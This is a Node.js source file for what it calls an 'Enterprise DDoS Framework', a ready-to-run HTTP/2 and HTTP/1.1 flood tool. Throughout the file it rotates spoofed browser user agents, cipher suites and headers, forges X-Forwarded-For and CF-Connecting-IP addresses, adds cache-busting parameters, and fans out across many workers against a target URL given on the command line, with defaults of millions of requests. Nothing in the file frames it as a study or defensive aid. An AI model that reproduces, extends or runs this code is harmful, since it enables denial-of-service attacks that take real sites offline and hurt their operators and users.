// ==================== ENTERPRISE RAW DDoS FRAMEWORK ====================
const tls = require('tls');
const net = require('net');
const http2 = require('http2');
const https = require('https');
const { constants } = require('crypto');
const dns = require('dns').promises;
const { URL } = require('url');
const cluster = require('cluster');
const os = require('os');
const crypto = require('crypto');

// ==================== PREMIUM USER AGENTS DATABASE ====================
const PREMIUM_USER_AGENTS = [
    // Chrome 120+ Desktop
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    
    // Chrome Mobile
    'Mozilla/5.0 (Linux; Android 14; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.210 Mobile Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/537.36 (KHTML, like Gecko) CriOS/120.0.6099.119 Mobile/15E148 Safari/537.36',
    
    // Firefox 121+
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14.2; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (X11; Linux i686; rv:121.0) Gecko/20100101 Firefox/121.0',
    
    // Safari 17+
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
    
    // Edge 120+
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.2210.144',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.2210.144',
    
    // Opera
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 OPR/106.0.0.0',
    
    // Brave
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Brave/120.0',
    
    // Vivaldi
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Vivaldi/6.5.3206.53',
    
    // Samsung Browser
    'Mozilla/5.0 (Linux; Android 14; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/20.0 Chrome/120.0.6099.210 Mobile Safari/537.36',
    
    // UC Browser
    'Mozilla/5.0 (Linux; U; Android 14; en-US; SM-S911B Build/UP1A.231005.007) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/120.0.6099.210 Mobile Safari/537.36 UCBrowser/13.5.0.1300',
    
    // Desktop Bot-like (legit)
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
    'Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)'
];

// ==================== ADVANCED CIPHER SUITES COLLECTION ====================
const ADVANCED_CIPHER_SUITES = {
    // TLS 1.3 Modern Suites
    TLS13: [
        'TLS_AES_256_GCM_SHA384',
        'TLS_CHACHA20_POLY1305_SHA256',
        'TLS_AES_128_GCM_SHA256',
        'TLS_AES_128_CCM_SHA256',
        'TLS_AES_128_CCM_8_SHA256'
    ],
    
    // TLS 1.2 ECDHE Suites
    TLS12_ECDHE: [
        'ECDHE-ECDSA-AES256-GCM-SHA384',
        'ECDHE-RSA-AES256-GCM-SHA384',
        'ECDHE-ECDSA-CHACHA20-POLY1305',
        'ECDHE-RSA-CHACHA20-POLY1305',
        'ECDHE-ECDSA-AES128-GCM-SHA256',
        'ECDHE-RSA-AES128-GCM-SHA256',
        'ECDHE-ECDSA-AES256-SHA384',
        'ECDHE-RSA-AES256-SHA384',
        'ECDHE-ECDSA-AES128-SHA256',
        'ECDHE-RSA-AES128-SHA256'
    ],
    
    // DHE Suites
    TLS12_DHE: [
        'DHE-RSA-AES256-GCM-SHA384',
        'DHE-RSA-AES128-GCM-SHA256',
        'DHE-RSA-CHACHA20-POLY1305',
        'DHE-RSA-AES256-SHA256',
        'DHE-RSA-AES128-SHA256'
    ],
    
    // AES Suites
    TLS12_AES: [
        'AES256-GCM-SHA384',
        'AES128-GCM-SHA256',
        'AES256-SHA256',
        'AES128-SHA256',
        'AES256-SHA',
        'AES128-SHA'
    ],
    
    // PSK Suites
    TLS12_PSK: [
        'PSK-AES256-GCM-SHA384',
        'PSK-CHACHA20-POLY1305',
        'PSK-AES256-CBC-SHA384',
        'PSK-AES128-GCM-SHA256'
    ],
    
    // Exotic/Rare Suites
    EXOTIC: [
        'ECDHE-ECDSA-CAMELLIA256-SHA384',
        'ECDHE-RSA-CAMELLIA256-SHA384',
        'DHE-RSA-CAMELLIA256-SHA256',
        'ECDHE-ECDSA-ARIA256-GCM-SHA384',
        'ECDHE-ECDSA-ARIA128-GCM-SHA256'
    ],
    
    // Browser-Specific Order
    CHROME_ORDER: [
        'TLS_AES_128_GCM_SHA256',
        'TLS_AES_256_GCM_SHA384',
        'TLS_CHACHA20_POLY1305_SHA256',
        'ECDHE-ECDSA-AES128-GCM-SHA256',
        'ECDHE-RSA-AES128-GCM-SHA256',
        'ECDHE-ECDSA-AES256-GCM-SHA384',
        'ECDHE-RSA-AES256-GCM-SHA384',
        'ECDHE-ECDSA-CHACHA20-POLY1305',
        'ECDHE-RSA-CHACHA20-POLY1305'
    ],
    
    FIREFOX_ORDER: [
        'TLS_AES_128_GCM_SHA256',
        'TLS_CHACHA20_POLY1305_SHA256',
        'TLS_AES_256_GCM_SHA384',
        'ECDHE-ECDSA-AES128-GCM-SHA256',
        'ECDHE-RSA-AES128-GCM-SHA256',
        'ECDHE-ECDSA-CHACHA20-POLY1305',
        'ECDHE-RSA-CHACHA20-POLY1305',
        'ECDHE-ECDSA-AES256-GCM-SHA384',
        'ECDHE-RSA-AES256-GCM-SHA384'
    ]
};

// ==================== ADVANCED ACCEPT HEADERS ====================
const ADVANCED_ACCEPT_HEADERS = [
    // Modern Chrome Full
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    
    // Chrome with AVIF
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    
    // Chrome Simple
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    
    // Firefox Modern
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
    
    // Safari
    'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    
    // Edge
    'text/html, application/xhtml+xml, application/xml;q=0.9, image/webp, image/apng, */*;q=0.8',
    
    // AJAX/API Requests
    'application/json, text/javascript, */*; q=0.01',
    'application/json, text/plain, */*',
    'application/json, */*',
    
    // Image Requests
    'image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8',
    
    // Asset Requests
    'text/css,*/*;q=0.1',
    'application/javascript, */*; q=0.01',
    
    // Mobile Specific
    'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    
    // Bot/Crawler
    'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.1'
];

// ==================== TLS FINGERPRINT GENERATOR ====================
class TLSFingerprintGenerator {
    static generateJA3() {
        const greasedVersions = ['0x0a0a', '0x1a1a', '0x2a2a'];
        const versions = ['771', '772']; // TLS 1.2, TLS 1.3
        const allCiphers = [
            '4865', '4866', '4867', '49195', '49196', '49199', 
            '52392', '52393', '52243', '52244', '52245', '52246'
        ];
        
        // Select 12-16 ciphers
        const selectedCiphers = [...allCiphers]
            .sort(() => Math.random() - 0.5)
            .slice(0, 12 + Math.floor(Math.random() * 4));
        
        const extensions = [
            '0', '5', '10', '11', '13', '16', '18', '21', '23', 
            '27', '35', '43', '45', '51', '17513', '65281', '65037'
        ];
        
        const ellipticCurves = ['29', '23', '24', '25', '256', '257'];
        const ellipticCurvePointFormats = ['0', '1', '2'];
        
        // Add grease
        if (Math.random() > 0.7) {
            selectedCiphers.unshift(greasedVersions[Math.floor(Math.random() * greasedVersions.length)]);
        }
        
        return {
            ja3: `${versions[Math.floor(Math.random() * versions.length)]},` +
                 `${selectedCiphers.join('-')},` +
                 `${extensions.sort(() => Math.random() - 0.5).slice(0, 10).join('-')},` +
                 `${ellipticCurves.sort(() => Math.random() - 0.5).slice(0, 4).join('-')},` +
                 `${ellipticCurvePointFormats.sort(() => Math.random() - 0.5).slice(0, 2).join('-')}`,
            ja3_hash: crypto.createHash('md5').update(this.ja3).digest('hex')
        };
    }
}

// ==================== RAW HTTP/2 ENGINE ====================
class RawHTTP2Engine {
    constructor(target, options = {}) {
        this.target = new URL(target);
        this.options = {
            concurrentStreams: 100,
            windowSize: 65535,
            enablePush: false,
            maxFrameSize: 16384,
            headerTableSize: 4096,
            ...options
        };
        
        this.sessions = [];
        this.stats = {
            requests: 0,
            success: 0,
            failed: 0,
            bytesSent: 0,
            bytesReceived: 0
        };
    }
    
    async createSession() {
        const tlsOptions = this.generateTLSOptions();
        const session = http2.connect(`https://${this.target.hostname}`, tlsOptions);
        
        session.on('error', (err) => {
            console.error('HTTP/2 Session Error:', err.message);
        });
        
        session.on('goaway', (errorCode, lastStreamID, opaqueData) => {
            console.log(`HTTP/2 GOAWAY: ${errorCode}, lastStream: ${lastStreamID}`);
        });
        
        session.on('frameError', (frameType, errorCode, streamID) => {
            console.error(`HTTP/2 Frame Error: ${frameType}, code: ${errorCode}, stream: ${streamID}`);
        });
        
        this.sessions.push(session);
        return session;
    }
    
    generateTLSOptions() {
        const cipherSuite = this.selectCipherSuite();
        
        return {
            servername: this.target.hostname,
            rejectUnauthorized: false,
            ciphers: cipherSuite,
            honorCipherOrder: false,
            minVersion: 'TLSv1.2',
            maxVersion: 'TLSv1.3',
            secureOptions: 
                constants.SSL_OP_ALL |
                constants.SSL_OP_NO_SSLv2 |
                constants.SSL_OP_NO_SSLv3 |
                constants.SSL_OP_NO_TLSv1 |
                constants.SSL_OP_NO_TLSv1_1 |
                constants.SSL_OP_CIPHER_SERVER_PREFERENCE,
            ecdhCurve: 'P-256:P-384:P-521:X25519',
            alpnProtocols: ['h2', 'http/1.1']
        };
    }
    
    selectCipherSuite() {
        const suites = [
            ...ADVANCED_CIPHER_SUITES.CHROME_ORDER,
            ...ADVANCED_CIPHER_SUITES.FIREFOX_ORDER,
            ...ADVANCED_CIPHER_SUITES.TLS13
        ];
        
        // Randomize and select 10-15 ciphers
        const selected = [...new Set(suites)]
            .sort(() => Math.random() - 0.5)
            .slice(0, 10 + Math.floor(Math.random() * 5));
        
        return selected.join(':');
    }
    
    generateHeaders() {
        const userAgent = PREMIUM_USER_AGENTS[Math.floor(Math.random() * PREMIUM_USER_AGENTS.length)];
        const accept = ADVANCED_ACCEPT_HEADERS[Math.floor(Math.random() * ADVANCED_ACCEPT_HEADERS.length)];
        
        return {
            ':method': 'GET',
            ':path': this.generatePath(),
            ':authority': this.target.hostname,
            ':scheme': 'https',
            'user-agent': userAgent,
            'accept': accept,
            'accept-language': 'en-US,en;q=0.9',
            'accept-encoding': 'gzip, deflate, br, zstd',
            'cache-control': 'no-cache',
            'pragma': 'no-cache',
            'upgrade-insecure-requests': '1',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'none',
            'sec-fetch-user': '?1',
            'sec-ch-ua': '"Not_A Brand";v="8", "Chromium";v="120"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'x-requested-with': Math.random() > 0.7 ? 'XMLHttpRequest' : '',
            'x-forwarded-for': this.generateRandomIP(),
            'cf-connecting-ip': this.generateRandomIP()
        };
    }
    
    generatePath() {
        const paths = [
            '/',
            '/index.html',
            '/home',
            '/api/v1/data',
            '/static/main.js',
            '/css/style.css',
            '/images/logo.png',
            '/api/status',
            '/robots.txt',
            '/sitemap.xml'
        ];
        
        const basePath = paths[Math.floor(Math.random() * paths.length)];
        const params = new URLSearchParams({
            _t: Date.now(),
            _r: crypto.randomBytes(8).toString('hex'),
            _v: Math.random().toString(36).substring(7),
            cb: crypto.randomBytes(4).toString('hex')
        });
        
        return `${basePath}?${params.toString()}`;
    }
    
    generateRandomIP() {
        return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
    }
    
    async sendRequest(session) {
        return new Promise((resolve, reject) => {
            const headers = this.generateHeaders();
            const req = session.request(headers);
            
            this.stats.requests++;
            
            req.on('response', (headers, flags) => {
                this.stats.success++;
                
                // Update window size for flow control
                if (Math.random() > 0.8) {
                    session.settings({ 
                        initialWindowSize: Math.floor(Math.random() * 65535) + 65535 
                    });
                }
            });
            
            req.on('data', (chunk) => {
                this.stats.bytesReceived += chunk.length;
            });
            
            req.on('end', () => {
                resolve(true);
            });
            
            req.on('error', (err) => {
                this.stats.failed++;
                reject(err);
            });
            
            // Send optional data for POST
            if (Math.random() > 0.8) {
                const postData = JSON.stringify({
                    timestamp: Date.now(),
                    nonce: crypto.randomBytes(16).toString('hex'),
                    data: crypto.randomBytes(32).toString('base64')
                });
                req.write(postData);
                this.stats.bytesSent += Buffer.byteLength(postData);
            }
            
            req.end();
        });
    }
    
    async startAttack(requests = 1000) {
        console.log(`🚀 Starting HTTP/2 attack on ${this.target.href}`);
        
        // Create multiple sessions
        for (let i = 0; i < this.options.concurrentStreams; i++) {
            await this.createSession();
        }
        
        console.log(`✅ Created ${this.sessions.length} HTTP/2 sessions`);
        
        // Start sending requests
        const promises = [];
        for (let i = 0; i < requests; i++) {
            const session = this.sessions[i % this.sessions.length];
            promises.push(this.sendRequest(session).catch(() => {}));
            
            // Rate limiting
            if (i % 100 === 0) {
                await new Promise(resolve => setTimeout(resolve, 10));
            }
        }
        
        await Promise.allSettled(promises);
        
        return this.stats;
    }
    
    destroy() {
        this.sessions.forEach(session => session.destroy());
    }
}

// ==================== RAW HTTP/1.1 ENGINE ====================
class RawHTTP11Engine {
    constructor(target, options = {}) {
        this.target = new URL(target);
        this.options = {
            concurrentConnections: 100,
            keepAlive: true,
            timeout: 10000,
            ...options
        };
        
        this.connections = [];
        this.stats = {
            requests: 0,
            success: 0,
            failed: 0,
            bytesSent: 0,
            bytesReceived: 0
        };
    }
    
    createConnection() {
        return new Promise((resolve, reject) => {
            const socket = tls.connect({
                host: this.target.hostname,
                port: this.target.port || 443,
                servername: this.target.hostname,
                rejectUnauthorized: false,
                ciphers: this.selectCipherSuite(),
                honorCipherOrder: false,
                minVersion: 'TLSv1.2',
                maxVersion: 'TLSv1.3',
                secureOptions: 
                    constants.SSL_OP_ALL |
                    constants.SSL_OP_NO_SSLv2 |
                    constants.SSL_OP_NO_SSLv3 |
                    constants.SSL_OP_NO_TLSv1 |
                    constants.SSL_OP_NO_TLSv1_1
            }, () => {
                resolve(socket);
            });
            
            socket.on('error', reject);
            socket.setTimeout(this.options.timeout);
        });
    }
    
    selectCipherSuite() {
        const suites = [
            ...ADVANCED_CIPHER_SUITES.TLS12_ECDHE,
            ...ADVANCED_CIPHER_SUITES.TLS12_DHE,
            ...ADVANCED_CIPHER_SUITES.TLS12_AES
        ];
        
        const selected = [...new Set(suites)]
            .sort(() => Math.random() - 0.5)
            .slice(0, 12 + Math.floor(Math.random() * 4));
        
        return selected.join(':');
    }
    
    generateRawRequest() {
        const userAgent = PREMIUM_USER_AGENTS[Math.floor(Math.random() * PREMIUM_USER_AGENTS.length)];
        const accept = ADVANCED_ACCEPT_HEADERS[Math.floor(Math.random() * ADVANCED_ACCEPT_HEADERS.length)];
        const path = this.generatePath();
        const ip = this.generateRandomIP();
        
        return `GET ${path} HTTP/1.1\r\n` +
               `Host: ${this.target.hostname}\r\n` +
               `User-Agent: ${userAgent}\r\n` +
               `Accept: ${accept}\r\n` +
               `Accept-Language: en-US,en;q=0.9\r\n` +
               `Accept-Encoding: gzip, deflate, br\r\n` +
               `Connection: ${this.options.keepAlive ? 'keep-alive' : 'close'}\r\n` +
               `Cache-Control: no-cache\r\n` +
               `Pragma: no-cache\r\n` +
               `Upgrade-Insecure-Requests: 1\r\n` +
               `X-Forwarded-For: ${ip}\r\n` +
               `CF-Connecting-IP: ${ip}\r\n` +
               `X-Real-IP: ${ip}\r\n` +
               `\r\n`;
    }
    
    generatePath() {
        const paths = ['/', '/index.php', '/api', '/static/main.css'];
        const base = paths[Math.floor(Math.random() * paths.length)];
        return `${base}?_=${Date.now()}&r=${crypto.randomBytes(4).toString('hex')}`;
    }
    
    generateRandomIP() {
        return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
    }
    
    async sendRawRequest(socket) {
        return new Promise((resolve, reject) => {
            const request = this.generateRawRequest();
            
            socket.write(request, 'utf8', (err) => {
                if (err) {
                    this.stats.failed++;
                    reject(err);
                    return;
                }
                
                this.stats.requests++;
                this.stats.bytesSent += Buffer.byteLength(request);
                
                // Handle response (but don't wait for it completely)
                socket.once('data', (data) => {
                    this.stats.bytesReceived += data.length;
                    
                    const response = data.toString();
                    if (response.includes('HTTP/1.1 200') || response.includes('HTTP/1.1 302')) {
                        this.stats.success++;
                    }
                    
                    resolve();
                });
                
                socket.once('error', () => {
                    this.stats.failed++;
                    resolve();
                });
                
                // Timeout
                setTimeout(() => {
                    resolve();
                }, 5000);
            });
        });
    }
    
    async startAttack(requests = 1000) {
        console.log(`🚀 Starting HTTP/1.1 raw attack on ${this.target.href}`);
        
        // Create connections
        for (let i = 0; i < this.options.concurrentConnections; i++) {
            try {
                const conn = await this.createConnection();
                this.connections.push(conn);
            } catch (err) {
                console.error(`Connection ${i} failed:`, err.message);
            }
        }
        
        console.log(`✅ Created ${this.connections.length} raw TLS connections`);
        
        // Send requests
        const promises = [];
        for (let i = 0; i < requests; i++) {
            const conn = this.connections[i % this.connections.length];
            promises.push(this.sendRawRequest(conn).catch(() => {}));
            
            // Rate control
            if (i % 50 === 0) {
                await new Promise(resolve => setTimeout(resolve, 5));
            }
        }
        
        await Promise.allSettled(promises);
        
        return this.stats;
    }
    
    destroy() {
        this.connections.forEach(conn => conn.destroy());
    }
}

// ==================== DISTRIBUTED ATTACK MANAGER ====================
class DistributedAttackManager {
    constructor(config) {
        this.config = {
            target: config.target,
            duration: config.duration || 300,
            totalRequests: config.totalRequests || 1000000,
            workers: config.workers || os.cpus().length * 2,
            protocol: config.protocol || 'http2', // http2, http11, mixed
            ...config
        };
        
        this.attackers = [];
        this.stats = {
            startTime: Date.now(),
            totalRequests: 0,
            successful: 0,
            failed: 0,
            bytesSent: 0,
            bytesReceived: 0
        };
    }
    
    async initialize() {
        console.log(`
╔══════════════════════════════════════╗
║     ENTERPRISE DDoS FRAMEWORK        ║
╠══════════════════════════════════════╣
║ Target: ${this.config.target.padEnd(30)}║
║ Duration: ${this.config.duration}s${' '.repeat(24)}║
║ Requests: ${this.config.totalRequests.toLocaleString().padEnd(26)}║
║ Workers: ${this.config.workers}${' '.repeat(28)}║
║ Protocol: ${this.config.protocol.toUpperCase()}${' '.repeat(26)}║
╚══════════════════════════════════════╝
        `);
        
        // Resolve DNS
        const ips = await this.resolveDNS();
        console.log(`📡 Resolved IPs: ${ips.join(', ')}`);
    }
    
    async resolveDNS() {
        const ips = new Set();
        
        try {
            const records = await dns.resolve4(this.target.hostname);
            records.forEach(ip => ips.add(ip));
        } catch (err) {
            console.warn('DNS resolution failed:', err.message);
            ips.add(this.target.hostname);
        }
        
        return Array.from(ips);
    }
    
    createAttacker() {
        switch (this.config.protocol) {
            case 'http2':
                return new RawHTTP2Engine(this.config.target, {
                    concurrentStreams: 100,
                    windowSize: 131072
                });
                
            case 'http11':
                return new RawHTTP11Engine(this.config.target, {
                    concurrentConnections: 50,
                    keepAlive: true
                });
                
            case 'mixed':
                return Math.random() > 0.5 ? 
                    new RawHTTP2Engine(this.config.target) :
                    new RawHTTP11Engine(this.config.target);
                    
            default:
                return new RawHTTP2Engine(this.config.target);
        }
    }
    
    async launchWorker(workerId, requests) {
        console.log(`👷 Worker ${workerId} starting with ${requests} requests`);
        
        const attacker = this.createAttacker();
        this.attackers.push(attacker);
        
        try {
            const stats = await attacker.startAttack(requests);
            
            // Update global stats
            this.stats.totalRequests += stats.requests;
            this.stats.successful += stats.success;
            this.stats.failed += stats.failed;
            this.stats.bytesSent += stats.bytesSent;
            this.stats.bytesReceived += stats.bytesReceived;
            
            console.log(`✅ Worker ${workerId} completed: ${stats.success}/${stats.requests} successful`);
        } catch (err) {
            console.error(`❌ Worker ${workerId} failed:`, err.message);
        }
    }
    
    async start() {
        await this.initialize();
        
        const requestsPerWorker = Math.ceil(this.config.totalRequests / this.config.workers);
        const startTime = Date.now();
        const endTime = startTime + (this.config.duration * 1000);
        
        console.log(`🚀 Launching ${this.config.workers} workers...`);
        
        // Launch workers
        const workerPromises = [];
        for (let i = 0; i < this.config.workers; i++) {
            workerPromises.push(this.launchWorker(i, requestsPerWorker));
            
            // Stagger worker start
            if (i % 10 === 0) {
                await new Promise(resolve => setTimeout(resolve, 100));
            }
        }
        
        // Monitor progress
        const monitorInterval = setInterval(() => {
            const elapsed = Date.now() - this.stats.startTime;
            const progress = (this.stats.totalRequests / this.config.totalRequests) * 100;
            const rps = this.stats.totalRequests / (elapsed / 1000);
            
            console.log(`
📊 REAL-TIME STATISTICS
──────────────────────
⏱️  Elapsed: ${(elapsed / 1000).toFixed(1)}s
📈 Progress: ${progress.toFixed(2)}%
🚀 RPS: ${rps.toFixed(0)}
✅ Success: ${this.stats.successful.toLocaleString()}
❌ Failed: ${this.stats.failed.toLocaleString()}
📤 Sent: ${(this.stats.bytesSent / 1024 / 1024).toFixed(2)} MB
📥 Received: ${(this.stats.bytesReceived / 1024 / 1024).toFixed(2)} MB
            `);
            
            // Check if duration expired
            if (Date.now() >= endTime || progress >= 100) {
                clearInterval(monitorInterval);
                this.stop();
            }
        }, 5000);
        
        await Promise.allSettled(workerPromises);
        clearInterval(monitorInterval);
        
        return this.generateReport();
    }
    
    stop() {
        console.log('🛑 Stopping all attackers...');
        this.attackers.forEach(attacker => attacker.destroy());
    }
    
    generateReport() {
        const elapsed = Date.now() - this.stats.startTime;
        
        return {
            target: this.config.target,
            duration: elapsed / 1000,
            totalRequests: this.stats.totalRequests,
            successful: this.stats.successful,
            failed: this.stats.failed,
            successRate: (this.stats.successful / this.stats.totalRequests) * 100,
            requestsPerSecond: this.stats.totalRequests / (elapsed / 1000),
            dataSent: `${(this.stats.bytesSent / 1024 / 1024).toFixed(2)} MB`,
            dataReceived: `${(this.stats.bytesReceived / 1024 / 1024).toFixed(2)} MB`,
            protocol: this.config.protocol,
            workers: this.config.workers
        };
    }
}

// ==================== MAIN EXPORT & CLI ====================
if (require.main === module) {
    const config = {
        target: process.argv[2] || '',
        duration: parseInt(process.argv[3]) || 600,
        totalRequests: parseInt(process.argv[4]) || 5000000,
        workers: parseInt(process.argv[5]) || 100,
        protocol: process.argv[6] || 'http2'
    };
    
    // Validate target
    try {
        new URL(config.target);
    } catch (err) {
        console.error('❌ Invalid target URL');
        process.exit(1);
    }
    
    // Start attack
    const manager = new DistributedAttackManager(config);
    
    manager.start()
        .then(report => {
            console.log(`
🎉 ATTACK COMPLETED SUCCESSFULLY
════════════════════════════════
${JSON.stringify(report, null, 2)}
            `);
            process.exit(0);
        })
        .catch(err => {
            console.error('❌ Attack failed:', err);
            process.exit(1);
        });
}

module.exports = {
    RawHTTP2Engine,
    RawHTTP11Engine,
    DistributedAttackManager,
    PREMIUM_USER_AGENTS,
    ADVANCED_CIPHER_SUITES,
    ADVANCED_ACCEPT_HEADERS
};